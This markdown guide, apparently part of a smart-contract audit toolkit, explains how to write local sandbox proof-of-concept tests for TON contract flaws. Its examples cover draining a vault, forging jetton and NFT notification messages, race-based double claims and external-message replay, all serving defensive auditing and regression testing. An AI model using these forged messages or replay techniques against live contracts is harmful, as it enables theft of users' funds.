# TON PoC guide (Blueprint + `@ton/sandbox`)

Use together with [../SKILL.md](../SKILL.md). Goal: every P0/P1 finding has a runnable Blueprint test proving the **impact** (balance drained, forged deposit credited, state and funds inconsistent, contract frozen/destroyed), not just "the transaction succeeded".

Sandbox and Blueprint usage follows ton-org/sandbox@4fb4a5c README (MIT; `printTransactionFees`, `blockchain.now`, `sendMessageIter`) and the ton-org/blueprint README (MIT; project and test commands). Further reading (CC-BY-SA-4.0, link only): https://docs.ton.org/contracts/blueprint/testing/overview . The `@ton/sandbox` / `@ton/test-utils` APIs change across versions; go by the version pinned in the project's `package.json`.

## 0. Environment

```bash
npm create ton@latest            # new project; skip for an existing one
npm install                      # dependencies: @ton/sandbox @ton/test-utils @ton/core @ton/blueprint
npx blueprint build --all        # compile all contracts
npx blueprint test               # run all tests; npx blueprint test <file name keyword> runs a subset
npx blueprint test --gas-report  # optional: gas report
```

Put PoC files in `tests/poc/<TON-xx>-<short-description>.spec.ts`. Write the "vulnerability exists" version first (attack succeeds + damage asserted); after the fix, change it to assert failure (`success: false, exitCode: <error code>`) and keep it as a regression test.

## 1. Skeleton

```ts
import { Blockchain, SandboxContract, TreasuryContract, printTransactionFees } from '@ton/sandbox';
import { beginCell, toNano, Cell } from '@ton/core';
import { compile } from '@ton/blueprint';
import '@ton/test-utils';
import { Vault } from '../../wrappers/Vault';

describe('PoC TON-01: anyone can withdraw', () => {
    let code: Cell;
    let blockchain: Blockchain;
    let owner: SandboxContract<TreasuryContract>;
    let attacker: SandboxContract<TreasuryContract>;
    let vault: SandboxContract<Vault>;

    beforeAll(async () => { code = await compile('Vault'); });

    beforeEach(async () => {
        blockchain = await Blockchain.create();               // a fresh chain for each test
        owner = await blockchain.treasury('owner');
        attacker = await blockchain.treasury('attacker');
        vault = blockchain.openContract(Vault.createFromConfig({ owner: owner.address }, code));
        await vault.sendDeploy(owner.getSender(), toNano('100'));
    });

    it('attacker drains vault', async () => {
        const before = await attacker.getBalance();
        // bypass the wrapper's default parameters and build the raw message body directly
        const res = await attacker.send({
            to: vault.address,
            value: toNano('0.05'),
            body: beginCell().storeUint(0x5a7e0001 /* op::withdraw */, 32).storeUint(0, 64).endCell(),
        });
        expect(res.transactions).toHaveTransaction({ from: attacker.address, to: vault.address, success: true });
        printTransactionFees(res.transactions);
        expect((await attacker.getBalance()) - before).toBeGreaterThan(toNano('90'));   // assert the impact
    });
});
```

Key points:
- Common `toHaveTransaction` fields: `from`, `to`, `op`, `success`, `aborted`, `exitCode` (compute phase), `actionResultCode` (action phase), `deploy`, `destroyed`, `endStatus`, `outMessagesCount`.
- **Do not rely only on the wrapper's `sendXxx`**: wrappers often hard-code the correct value/mode/op, masking missing checks in the contract. For attack steps, build the body yourself with `treasury.send({ to, value, body, bounce })`.
- Time: `blockchain.now = Math.floor(Date.now() / 1000) + 3600;` (affects `now()` / `blockchain.now()`).

## 2. Forged notifications (TON-02, TON-34, TON-35)

```ts
it('fake transfer_notification is credited', async () => {
    const body = beginCell()
        .storeUint(0x7362d09c, 32)            // transfer_notification
        .storeUint(0, 64)                     // query_id
        .storeCoins(toNano('1000000'))        // forged jetton amount
        .storeAddress(attacker.address)       // forged from
        .storeBit(0)                          // forward_payload in-place (empty)
        .endCell();
    const res = await attacker.send({ to: dex.address, value: toNano('0.1'), body });
    expect(res.transactions).toHaveTransaction({ from: attacker.address, to: dex.address, success: true });
    expect(await dex.getDepositOf(attacker.address)).toEqual(toNano('1000000'));  // credited without depositing anything
});
```

- Forged Jetton `internal_transfer` (TON-34): send op `0x178d4519` directly from the attacker treasury to the **victim's jetton wallet**, and assert the `getWalletData()` balance increases.
- Forged NFT `ownership_assigned`: send op `0x05138d91` (standard TEP-62 value; go by the project code) to the receiving contract, and assert it is credited as a real NFT.

## 3. Partial execution and bounce (TON-08, TON-17, TON-23)

```ts
it('downstream failure leaves state inconsistent', async () => {
    // attach an amount that just passes the entry check but cannot pay for later hops
    const res = await user.send({ to: router.address, value: toNano('0.031'), body: swapBody });
    printTransactionFees(res.transactions);                                  // find the failing hop
    expect(res.transactions).toHaveTransaction({ from: router.address, to: pool.address, success: false });
    // assert: router has deducted / pool has updated, but the user received neither output nor refund
    expect(await pool.getReserves()).not.toEqual(reservesBefore);
    expect(await jettonWalletOf(user).getBalance()).toEqual(balanceBefore - amountIn);
});
```

- Ways to make downstream fail: insufficient attached value, target not deployed (non-bounceable to an uninitialized address), target frozen, target contract `throw`s on that op.
- Check whether a bounce occurs: `toHaveTransaction({ from: pool.address, to: router.address, inMessageBounced: true })` (field name depends on the `@ton/test-utils` version), and assert the router restores state after the bounce.

## 4. Races and interleaving (TON-24)

By default `blockchain.sendMessage` runs the whole trace to completion. To interleave two flows, use the step-by-step iteration interface (e.g. `blockchain.sendMessageIter(msg)`, where each `next()` processes one transaction; the name depends on the sandbox version):

```ts
const it1 = await blockchain.sendMessageIter(internal({ from: attacker.address, to: vault.address, value: toNano('1'), body: claimBody }));
const it2 = await blockchain.sendMessageIter(internal({ from: attacker.address, to: vault.address, value: toNano('1'), body: claimBody }));
await it1.next(); await it2.next();      // both flows pass the "not yet claimed" check at hop 1
for await (const _ of it1) {}            // then run each to completion
for await (const _ of it2) {}
expect(await attacker.getBalance()).toBeGreaterThan(expectedSingleClaim);   // claimed twice
```

Import `internal` / `external` from `@ton/core` or the sandbox utilities (depends on the version).

## 5. External message replay and gas draining (TON-05, TON-06)

```ts
import { external } from '@ton/core';
const signed = buildSignedExternal(ownerKey, { seqno: 0, validUntil: blockchain.now! + 60, to: attacker.address, amount: toNano('1') });
await blockchain.sendMessage(external({ to: wallet.address, body: signed }));
await blockchain.sendMessage(external({ to: wallet.address, body: signed }));   // replay
expect(await attacker.getBalance()).toBeGreaterThan(before + toNano('1.9'));

// TON-06: an external message with a bad signature must not consume the contract balance
const bal0 = (await blockchain.getContract(wallet.address)).balance;
await expect(blockchain.sendMessage(external({ to: wallet.address, body: garbage }))).rejects.toThrow(); // external message rejected when not accepted
const bal1 = (await blockchain.getContract(wallet.address)).balance;
expect(bal1).toEqual(bal0);              // if the balance decreased → accept happens before validation
```

## 6. Modes and balances (TON-13~16, TON-19)

- Read the contract balance: `(await blockchain.getContract(addr)).balance`.
- TON-13: an ordinary user triggers the refund path; assert the amount received ≫ the attached value.
- TON-16: after triggering the destroy path, `toHaveTransaction({ to: target.address, destroyed: true })`, then send an in-flight message to that address and assert where the funds go.
- TON-19: after triggering the "transfer everything out" path, check whether the balance is 0; you can set `blockchain.now += a long time` and then send a message to observe storage fee deduction and state (whether `endStatus` becomes frozen).

## 7. Reproducing Misti results

```bash
misti contracts/ --output-format json -O security-audit/raw/misti/   # Tact projects; directory, writes warnings.json
misti contracts/ -A                                                      # enable all detectors (including optional ones)
```

Map each HIGH/CRITICAL result to the item marked "Misti detector: xxx" in `refs/items-*.md`, and write those with funds impact up as sandbox PoCs as above.

## 8. Report attachments

- Test file path, test name, full output of `npx blueprint test <name>`.
- The trace printed by `printTransactionFees` (mark the failing hop and exitCode).
- Fix patch + the failure assertion result of the same test after the fix.
